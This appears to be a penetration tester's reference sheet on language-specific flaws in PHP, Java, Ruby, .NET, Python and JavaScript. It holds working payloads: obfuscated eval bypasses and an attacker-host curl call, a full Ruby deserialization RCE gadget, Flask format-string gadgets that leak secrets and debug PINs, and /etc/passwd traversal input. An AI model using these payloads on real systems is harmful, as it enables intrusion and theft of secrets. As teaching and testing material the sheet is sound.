# Language-Specific Vulnerabilities


## PHP

### Type Juggling

PHP does not require explicit type definition in variable declaration. In this case, the type of a variable is determined by the value it stores, by the use of the loose comparison operator `==`. 

An attacker can abuse this behaviour in order to bypass restrictions or elevate privileges:

```php
"5" == 5 // True

0 == 0.0 // True

5 == "5 and a string" // True for PHP < 8

0 == "String without numbers" // True for PHP < 8
```

Note: from PHP 8.0 some loose comparisons are treated differently: [PHP 8.0 Backward Incompatible Changes](https://www.php.net/manual/en/migration80.incompatible.php)

### Magic Methods

Magic methods are a special subset of methods that you do not have to explicitly invoke. Instead, they are invoked automatically whenever a particular event or scenario occurs.

Some languages have magic methods that are invoked automatically **during** the deserialization process. For example, PHP's `unserialize()` method looks for and invokes an object's `__wakeup()` magic method.
Java deserialization, the same applies to the `ObjectInputStream.readObject()`.

References:

- [PHP Magic Methods](https://www.php.net/manual/en/language.oop5.magic.php)
- [Java Magic Methods](https://dev.to/njnareshjoshi/java-serialization-magic-methods-and-their-uses-with-example-4beo)
- [Python Magic Methods](https://medium.com/@ayeshasidhikha188/a-journey-through-pythons-magic-methods-a35c79b856c7)

### PHAR

When dealing with user input passed to function such as `include()` , `fopen()`or `file_exists()`, **if an arbitrary file upload** is possible, an attacker can upload an evil `PHAR` archive to the server and abuse the implicit metadata deserialization by using the`phar://` stream.

Useful resources:

- [PHAR-JPEG Polyglot](https://github.com/kunte0/phar-jpg-polyglot)
- [PHPGCC](https://github.com/ambionics/phpggc)

### Apache Misconfigurations

The following directive instructs Apache to consider all the binaries in `/usr/bin` as CGI executable scripts; this may allow an attacker to achieve RCE by abusing binaries that are commonly installed in this directory, such as `curl`, `python3`, etc.

```conf
LoadModule cgi_module modules/mod_cgi.so
...
ScriptAlias /cgi-bin /usr/bin
```

Example of command execution - passing arguments to CGI script:

```
http://vulnerable.server/cgi-bin/curl?https://attacker.evil
```

### Bypasses

#### disable_functions and open_basedir bypass

References:

- [https://infosecwriteups.com/how-i-bypassed-disable-functions-in-php-to-get-a-remote-shell-48b827d54979](https://infosecwriteups.com/how-i-bypassed-disable-functions-in-php-to-get-a-remote-shell-48b827d54979)
- [https://0xdf.gitlab.io/2019/08/02/bypassing-php-disable_functions-with-chankro.html](https://0xdf.gitlab.io/2019/08/02/bypassing-php-disable_functions-with-chankro.html)

#### hash_hmac

When passing an array as second argument of `hash_hmac`, the result is `false`, as shown below:

```php
$hmac = hash_hmac('sha256', Array(), "SecretKey");
echo $hmac === false;
# true
```

This behaviour can be abused to bypass check such as:

```php
<?php
if (empty($_GET['h']) || empty($_GET['host'])) {
   header('HTTP/1.0 400 Bad Request');
   print("missing get parameter");
   die();
}
require("secret.php"); //set $secret var
if (isset($_GET['n'])) {
   $secret = hash_hmac('sha256', $_GET['n'], $secret);
}

$hm = hash_hmac('sha256', $_GET['host'], $secret);
if ($hm !== $_GET['h']){
  header('HTTP/1.0 403 Forbidden');
  print("extra security check failed");
  die();
}
?>
```

By providing an array as the query param `n`, this will result into the `$secret` variable to be set to `false` and therefore it's possible to bypass the check by providing an hash generated as follows:

```php
hash_hmac('sha256','something',false) 
```

In order for the `n` query parameter to be evaluated as array, it has to be provided as follows:

```
http://target.url?n[]=
```

Reference [here](https://www.securify.nl/blog/spot-the-bug-challenge-2018-warm-up/).

#### Eval Filter bypasses

When a blacklist is in place, it's possible to user the following bypasses.

For PHP < 7 - Dynamic Function definition: 

```php
// https://www.php.net/manual/en/function.create-function.php
$newfunc = create_function('$p1,$p2', 'return "ln($a) + ln($b) = " . log($a * $b);'); $newfunc(2, M_E) . "\n";
```

Simple dynamic function invocation (with `rot13` encoding):

```php
$command = 'system';
$encoded_command = str_rot13($command);
$parameters = 'curl http://192.168.45.203:8000';
$encoded_parameters = str_rot13($parameters);
$payload = '$f=str_rot13("'.$encoded_command.'"); 
echo '$f(str_rot13("'.$encoded_parameters.'"));';
```


Dynamic function invocation using `get_defined_functions` in combination with `array_search` and filter bypass with URL-encoding (`urldecode`):

```php
get_defined_functions()["internal"][array_search(urldecode("%65%78%65%63"), get_defined_functions()["internal"])]("whoami");
```

Dynamic function invocation using reflection and filter bypass with URL-encoding (`urldecode`):

```php
(new ReflectionFunction(urldecode('%65%78%65%63')))->invoke('whoami');
```

Dynamic function invocation using reflection and filter bypass with string replace (`str_replace`):

```php
(new ReflectionFunction(str_replace("z", "e","zxzc")))->invoke('hostname');
```

Dynamic function invocation using reflection and filter bypass with `implode`:

```php
(new ReflectionFunction(implode("x", array("e","ec"))))->invoke('hostname');
```

Dynamic function invocation using reflection and filter bypass with `strip_tags`:

```php
(new ReflectionFunction(strip_tags("ex<a>ec")))->invoke('hostname');
```


List of useful encoding functions:

- Base64: [base64_encode](https://www.php.net/manual/en/function.base64-encode.php) - [base64_decode](https://www.php.net/manual/en/function.base64-decode.php)
- Rot13: [str_rot13](https://www.php.net/manual/it/function.str-rot13.php)
- Hexadecimal: [bin2hex](https://www.php.net/manual/en/function.bin2hex.php) - [hex2bin](https://www.php.net/manual/en/function.hex2bin.php)
- URL-encoding: [urlencode](https://www.php.net/manual/en/function.urlencode.php) - [urldecode](https://www.php.net/manual/en/function.urldecode.php)
- GZIP: [gzencode](https://www.php.net/manual/en/function.gzencode.php) - [gzdecode](https://www.php.net/manual/en/function.gzdecode.php)

\***Note**: these are a scenarios in which the payload is passed to the `eval` function.

#### filter_var and parse_url bypasses

Consider the following code:

```php
// check if argument is a valid URL
if(filter_var($url, FILTER_VALIDATE_URL)) {
  // parse URL
  $r = parse_url($url);
  print_r($r);
  // check if host ends with google.com
  if(preg_match('/google\.com$/', $r['host'])) {
	 // get page from URL
	 exec('curl -v -s "'.$r['host'].'"', $a);
	 print_r($a);
  } else {
	 echo "Error: Host not allowed";
  }
} else {
  echo "Error: Invalid URL";
}
```

The `filter_var` and `parse_url` (host ending with `google.com`) checks can be bypassed as follows:

```php
$url = "0://evil.com:80;google.com:80/";
```

- Protocol `0` instead of `http` is needed to pass the `filter_var` check which would not allow a semicolon `;` in a URL using `http` protocol.
- `evil.com:80;google.com:80` is parsed as the hostname by `parse_url` since this method does not comply to the RFC 3986.
- The ports `:80`are needed in order to `google.com` not being parsed as a part of the hostname by `curl`.
- The semicolon `;` can also be replaced by a comma `,`

References:

- [https://medium.com/@omarelsayed161/web-challenge-ctf-htb-why-parse-url-with-curl-is-dangerous-php-0dd691b9de46](https://medium.com/@omarelsayed161/web-challenge-ctf-htb-why-parse-url-with-curl-is-dangerous-php-0dd691b9de46)
- [https://medium.com/@themiddleblue/php-ssrf-techniques-9d422cb28d51](https://medium.com/@themiddleblue/php-ssrf-techniques-9d422cb28d51)


## Java
### ysoserial

 From Java versions 16 and above, you need to set a series of command-line arguments for Java to run ysoserial:
 
```shell
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED  --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar ysoserial-all.jar [payload] '[command]'
```

The `URLDNS` chain triggers a DNS lookup for a supplied URL:

- It does not rely on the target application using a specific vulnerable library and works in **any known Java version.**

`JRMPClient` is another universal chain that you can use for initial detection:

- It causes the server to try establishing a TCP connection to the supplied IP address. This chain may be useful in environments where all outbound traffic is firewalled, including DNS lookups.
## Ruby

Universal RCE Gadget for  Ruby <= 3.0.2:

```ruby
# Autoload the required classes
Gem::SpecFetcher
Gem::Installer

require 'base64'
# prevent the payload from running when we Marshal.dump it
module Gem
  class Requirement
    def marshal_dump
      [@requirements]
    end
  end
end

wa1 = Net::WriteAdapter.new(Kernel, :system)

rs = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1)
rs.instance_variable_set('@git_set', "rm /home/carlos/morale.txt")

wa2 = Net::WriteAdapter.new(rs, :resolve)

i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0)
i.instance_variable_set('@header', "aaa")


n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i)
n.instance_variable_set('@debug_output', wa2)

t = Gem::Package::TarReader.allocate
t.instance_variable_set('@io', n)

r = Gem::Requirement.allocate
r.instance_variable_set('@requirements', t)

payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.encode64(payload)
```

## .NET
 
 The `ObjectDataProvider` gadget enables attackers to execute arbitrary methods on wrapped objects during deserialization by manipulating its properties, facilitating remote code execution or other malicious actions. Its capabilities include:

- Wrapping an arbitrary object inside an `ObjectDataProvider` instance to use it as a binding source, which is typically used to bind data from a source object to a target UI element.
- Allowing the attacker to specify a method to invoke on the wrapped object by setting the `MethodName` property.
- Passing parameters to the method via the `MethodParameters` property.
- Triggering the invocation of the specified method on the wrapped object simply by setting the `MethodName` property, which internally calls the `Refresh` method leading to method execution.
- Not violating `XmlSerializer` limitations, making it an excellent candidate for payloads in XML-based deserialization attacks.
- Being implemented in the `System.Windows.Data` namespace within `PresentationFramework.dll`, which is commonly present on Windows systems with .NET Framework.

Example of `ObjectDataProvider` usage:

```c#
ObjectDataProvider odp = new ObjectDataProvider();
odp.ObjectInstance = new TargetClass();
odp.MethodName = "TargetMethod";
odp.MethodParameters.Add("Target Method Param 1");
...
odp.MethodParameters.Add(1337); //Target Method param N
```

Please note that an `ObjectDataProvider` instance cannot be serialized "as-is" because the .NET `XmlSerializer` has limitations: **it can only serialize public properties and fields, and it cannot serialize class methods or certain complex types directly**. 

- The ObjectDataProvider class involves method calls and internal state that XmlSerializer cannot handle properly on its own.

To overcome this, the `ObjectDataProvider` instance can be wrapped inside an `ExpandedWrapper` class. The `ExpandedWrapper` class acts as a generic container that allows specifying the types of the encapsulated objects and exposes their properties in a way that `XmlSerializer` can serialize. 

- Essentially, the `ExpandedWrapper` provides a serializable projection of the `ObjectDataProvider`, enabling the serialization of its relevant public properties (like `MethodName` and `MethodParameters`) while satisfying `XmlSerializer`'s constraints.

Example of wrapping using the `ExpandedWrapper` class:

```c#
ExpandedWrapper<TargetClass, ObjectDataProvider> wrapper = new();

wrapper.ProjectedProperty0 = new ObjectDataProvider();
wrapper.ProjectedProperty0ObjectInstance = new TargetClass();
wrapper.ProjectedProperty0.MethodName = "TargetMethod";
wrapper.ProjectedProperty0.MethodParameters.Add("Target Method Param 1");
...
wrapper.ProjectedProperty0.MethodParameters.Add(1337); //Target Method param N
```


Useful tool: [ysoserial.net](https://github.com/pwntester/ysoserial.net).

## Python
### String Format Vulnerability

The following is vulnerable to string format injection:

```python
SECRET='FuckYou!'

class TestClass():
	def __init__(self):
		# Do something
		pass

@app.route('/test', methods=['GET'])
def test():
	user_input = request.args.get('user_input')
	string = f"Your bullshit here: {user_input}"
	test_obj = TestClass()  
	return string.format(inj=test_obj)
```

This code is vulnerable because it uses the string's `format` method on a string which is constructed using user provided input without any validation or sanitization.

In this scenario, it's possible to leak the `SECRET` value by providing the following payload:

```python
user_input = '{inj.__init__.__globals__[SECRET]}'
# This would result in the following string
string = 'Your bullshit here: {inj.__init__.__globals__[SECRET]}'
# Which would then evaluate to the following string after the value
return 'Your bullshit here: FuckYou!'
```

This is possible since `str.format()` method can evaluate expressions within the format string, allowing access to variables and object details; the vulnerable code passes to `format`an object of the class `TestClass`, allowing therefore to access any member of this class. 

Following a slightly different code which behaves exactly as the previous:

```python
SECRET='FuckYou!'
def myvalue():
	# do something
	pass
	
@app.route('/test', methods=['GET'])
def test():
	user_input = request.args.get('user_input')
	string = f"Your bullshit here: {user_input}"
	test_obj = TestClass()  
	return string.format(inj=myvalue)
```

This time, the value passed to `format` is not an object but a method. Therefore the payload slightly changes as follows:

```python
user_input = '{inj.__globals__[SECRET]}'
# This would result in the following string
string = 'Your bullshit here: {inj.__globals__[SECRET]}'
# Which would then evaluate to the following string after the value
return 'Your bullshit here: FuckYou!'
```

Following some Flask gadgets:

```python
{self.__init__.__globals__[config][API_KEY]}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
{ua.__class__.__init__.__globals__[t].sys.modules[threading]._active[%s]._target.__self__.app.pin}
{ua.__class__.__init__.__globals__[t].sys.modules[threading]._active[%s]._target.__self__.app.secret}
```

Reference:

- [Vulnerability in str.format() in Python](https://www.geeksforgeeks.org/python/vulnerability-in-str-format-in-python/)
- [Python - Format String Vulnerabilities](https://www.offensiveweb.com/docs/programming/python/format-string/)

### Class Pollution

A code such as the following is vulnerable to Class Pollution since it uses user-provided input to set the attributes for an object. This could lead to authentication bypasses or RCE:

```python
SECRET = "Yo mama!"

def update_obj(tornado, updated):
    for index, value in tornado.items():
        if hasattr(updated, "__getitem__"):
            if updated.get(index) and type(value) == dict:
                update_obj(value, updated.get(index))
            else:
                updated[index] = value
        elif hasattr(updated, index) and type(value) == dict:
            update_obj(value, getattr(updated, index))
        else:
            setattr(updated, index, value)


class SomeObject:
    def __init__(self, attr1, attr2):
        self.attr1 = attr1
        self.attr2 = attr2

    def serialize(self):
        return vars(self)
        
# Exploit
if __name__ == "__main__":
    obj = SomeObject("some value1", "some value2")
    update_obj({"__init__": {"__globals__": {"SECRET": "Fuck you!"}}}, obj)
    print(SECRET)
# > Fuck you!
```

## Javascript

The following regex is bypassable using a newline:

```javascript
const ID_REGEX = /^[0-9]+$/m;

export default function handler({ query }, res) {
 ...
  // Check format
  if (!ID_REGEX.test(query.id)) {
    console.error("Invalid format:", query.id);
    res.status(400).end("Invalid format");
    return;
  }
 ...
}
```

- `?id=1%0a` or `?id=1%0a`

The following code is bypassable by mean of type confusion:

```javascript
// Prevent directory traversal
  if (query.id.includes("/") || query.id.includes("..")) {
    console.error("DIRECTORY TRAVERSAL DETECTED:", query.id);
    res.status(400).end("DIRECTORY TRAVERSAL DETECTED?!? This incident will be reported.");
    return;
  }
```

- `?id=1&id=../../../../../../etc/passwd`

This is possible due to the fact that the `id` query param will be considered as an array such as `["1", "../../../../../../etc/passwd"]` ; when invoking the `includes`function, none of `"/"` or `".."` are element of that array, therefore passing the check.